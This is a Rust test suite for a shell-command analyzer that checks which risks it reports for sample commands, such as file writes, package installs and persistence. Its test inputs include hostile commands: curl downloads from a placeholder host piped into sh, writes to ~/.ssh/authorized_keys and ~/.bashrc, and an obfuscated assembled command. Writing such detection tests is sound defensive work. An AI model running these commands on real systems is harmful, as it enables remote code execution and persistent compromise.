use std::process::{Command, Stdio};

fn review(text: &str) -> String {
    let dir = tempfile::tempdir().unwrap();
    let result = Command::new(env!("CARGO_BIN_EXE_sheath"))
        .args(["analyze", "--", text])
        .current_dir(dir.path())
        .env("HOME", dir.path())
        .env("PATH", "/usr/bin:/bin")
        .env_remove("SHEATH_POLICY")
        .stdin(Stdio::null())
        .output()
        .unwrap();
    assert!(result.status.success(), "{result:?}");
    assert_eq!(dir.path().read_dir().unwrap().count(), 0, "{result:?}");
    assert!(result.stderr.is_empty(), "{result:?}");
    String::from_utf8(result.stdout).unwrap()
}

#[test]
fn analysis_never_dispatches_or_opens_redirects() {
    let report = review("echo hello | cat > output");
    for item in ["Review only", "stdin <- pipe", "write_file", "output"] {
        assert!(report.contains(item), "{report}");
    }
    assert!(review("echo $(touch marker)").contains("No script commands executed"));
    assert!(review("missing-tool argument").contains("not found in PATH"));
    let pipe = review("curl https://example.invalid/script | sh");
    assert!(
        pipe.contains("network: requested") && pipe.contains("DANGER"),
        "{pipe}"
    );
}

fn symbolic(text: &str) -> String {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("script"), text).unwrap();
    let result = Command::new(env!("CARGO_BIN_EXE_unpipe"))
        .args(["--inventory", "script"])
        .current_dir(dir.path())
        .env("HOME", dir.path())
        .env_remove("SHEATH_POLICY")
        .stdin(Stdio::null())
        .output()
        .unwrap();
    assert!(result.status.success(), "{result:?}");
    String::from_utf8(result.stdout).unwrap()
}

#[test]
fn binary_writes_cover_direct_commands_redirects_and_children() {
    for text in [
        "cp local /usr/bin/tool",
        "sudo install -m 755 local /usr/local/bin/tool",
        "echo hello >> /opt/homebrew/bin/tool",
        "mv file /sbin/tool",
        "touch /lib/module",
        "chmod +x /usr/lib/tool",
        "ln -s local /bin/tool",
    ] {
        for report in [review(text), symbolic(text)] {
            assert!(report.contains("write_system_bin"), "{text}: {report}");
        }
    }
    for text in [
        "echo hello > ~/.local/bin/tool",
        "cp local $HOME/.local/bin/tool",
    ] {
        for report in [review(text), symbolic(text)] {
            assert!(report.contains("write_user_bin"), "{text}: {report}");
        }
    }
    for text in [
        "cat /usr/bin/tool",
        "touch /usr/binary/file",
        "touch ~/.local/binary/file",
    ] {
        for report in [review(text), symbolic(text)] {
            assert!(
                !report.contains("write_system_bin") && !report.contains("write_user_bin"),
                "{text}: {report}"
            );
        }
    }
}

#[test]
fn package_scope_agrees_in_both_analyzers() {
    for (text, scope) in [
        ("sudo apt-get install example", "system"),
        ("pacman -S example", "system"),
        ("dpkg -i example.deb", "system"),
        ("zypper install example", "system"),
        ("brew install example", "system"),
        ("pkg install example", "system"),
        ("npm install -g example", "global"),
        ("pip install example", "global"),
        ("pip install --user example", "user"),
        ("uv tool install example", "user"),
        ("cargo install example", "user"),
        ("npm install example", "workspace"),
        ("uv pip install example", "workspace"),
        ("uv sync", "workspace"),
        ("cargo add example", "workspace"),
        ("cargo check", "workspace"),
        ("cargo run", "workspace"),
        ("cargo build", "workspace"),
        ("dpkg -s example", "query"),
        ("pacman -Qi example", "query"),
    ] {
        for report in [review(text), symbolic(text)] {
            assert!(
                report.contains(&format!("package manager · {scope}")),
                "{text}: {report}"
            );
            assert_eq!(
                report.contains("write_system_bin"),
                matches!(scope, "system" | "global"),
                "{text}: {report}"
            );
            assert_eq!(
                report.contains("write_user_bin"),
                matches!(scope, "user" | "global"),
                "{text}: {report}"
            );
        }
    }
}

#[test]
fn compression_tracks_destinations_and_input_removal() {
    for (text, action, output, remove) in [
        ("zip -r bundle.zip data", "compress", "bundle.zip", false),
        (
            "unzip bundle.zip -d /usr/local/bin",
            "extract archive",
            "write_system_bin",
            false,
        ),
        ("gzip data", "compress", "data.gz", true),
        ("gunzip data.gz", "decompress", "data", true),
        ("bzip2 -k data", "compress", "data.bz2", false),
        ("bunzip2 data.bz2", "decompress", "data", true),
    ] {
        for report in [review(text), symbolic(text)] {
            assert!(
                report.contains(action) && report.contains(output),
                "{text}: {report}"
            );
            assert_eq!(
                report.contains("delete_file") || report.contains("removes original"),
                remove,
                "{text}: {report}"
            );
        }
    }
    for text in [
        "gzip -dc data.gz",
        "zcat data.gz",
        "unzip -p data.zip",
        "bzip2 -c data",
    ] {
        let report = review(text);
        assert!(
            report.contains("read_file")
                && !report.contains("write_file")
                && !report.contains("delete_file"),
            "{text}: {report}"
        );
        assert!(symbolic(text).contains("writes 0"), "{text}");
    }
}

#[test]
fn shared_security_findings_reach_both_presenters() {
    for (text, finding) in [
        (
            "cp file ~/.ssh/authorized_keys",
            "[HIGH] persistence · modifies SSH authorization",
        ),
        (
            "echo hello >> ~/.bashrc",
            "[HIGH] persistence · modifies shell startup configuration",
        ),
        ("cat ~/.ssh/config", "[HIGH] sensitive path"),
        ("sudo apt install example", "[HIGH] package change"),
        ("chmod +x ~/.local/bin/tool", "[HIGH] binary change"),
        (
            "curl https://example.invalid/install.sh | env sh",
            "[CRITICAL] download execution",
        ),
        (
            "echo hello # \u{202e}",
            "bidirectional Unicode control U+202E at 1:14",
        ),
        ("sudo systemctl enable example", "[HIGH] persistence"),
        (
            "launchctl bootstrap system agent.plist",
            "[HIGH] persistence",
        ),
        ("crontab schedule", "[HIGH] persistence"),
        (
            r#"name=$(printf '\145cho'); "$name" hello"#,
            "[CRITICAL] found obfuscated/assembled command",
        ),
        (
            "curl -o script https://example.invalid/install.sh && sh script",
            "[CRITICAL] download execution",
        ),
    ] {
        for report in [review(text), symbolic(text)] {
            assert_eq!(report.matches(finding).count(), 1, "{text}: {report}");
            assert!(!report.contains(['\u{202e}', '\x1b']));
        }
    }
}

#[test]
fn printing_paths_and_reading_startup_files_are_not_persistence() {
    for text in [
        "echo ~/.ssh/authorized_keys /etc/cron.d/example",
        "echo backup > ~/.profile.bak",
        "cat ~/.bashrc",
        "crontab -l",
        "systemctl status example",
        "printf 'hello' | cat",
        "echo hello > ~/.ssh-backup/file",
    ] {
        for report in [review(text), symbolic(text)] {
            assert!(
                !report.contains("[HIGH] persistence") && !report.contains("CRITICAL"),
                "{text}: {report}"
            );
            if text.starts_with("echo") {
                assert!(!report.contains("[HIGH] sensitive path"), "{report}");
            }
        }
    }
}

#[test]
fn local_rules_cannot_hide_findings_or_expose_expanded_secrets() {
    let home = tempfile::tempdir().unwrap();
    let policy = home.path().join("policy.toml");
    std::fs::write(&policy, "[[when]]\ntool = 'cp'\ncaps = []\n").unwrap();
    let result = Command::new(env!("CARGO_BIN_EXE_sheath"))
        .args(["analyze", "--", "cp $SECRET ~/.ssh/authorized_keys"])
        .current_dir(home.path())
        .env("SHEATH_POLICY", &policy)
        .env("HOME", home.path())
        .env("SECRET", "private-input")
        .output()
        .unwrap();
    assert!(result.status.success(), "{result:?}");
    let report = String::from_utf8(result.stdout).unwrap();
    assert!(
        report.contains("[HIGH] persistence") && !report.contains("private-input"),
        "{report}"
    );
}

#[test]
fn pipeline_findings_follow_decoded_wrappers_and_stream_origins() {
    let command = "curl https://example.invalid/file | cat | env sh";
    for report in [review(command), symbolic(command)] {
        assert!(
            report.contains("DANGER · Text piped into a shell"),
            "{report}"
        );
        assert_eq!(
            report.matches("[CRITICAL] download execution").count(),
            1,
            "{report}"
        );
    }
    for command in [
        "echo text | env echo sh",
        "echo text | env nice echo zsh",
        "curl -o data https://example.invalid/file | cat",
    ] {
        for report in [review(command), symbolic(command)] {
            assert!(!report.contains("CRITICAL"), "{command}: {report}");
        }
    }
    let redirected = "curl https://example.invalid/tool > script && sh < script";
    for report in [review(redirected), symbolic(redirected)] {
        assert!(report.contains("[CRITICAL] download execution"), "{report}");
    }
    for report in [
        review("curl -o tool https://example.invalid/tool && ./tool"),
        symbolic("curl -o tool https://example.invalid/tool && ./tool"),
    ] {
        assert!(report.contains("[HIGH] download execution"), "{report}");
    }
}
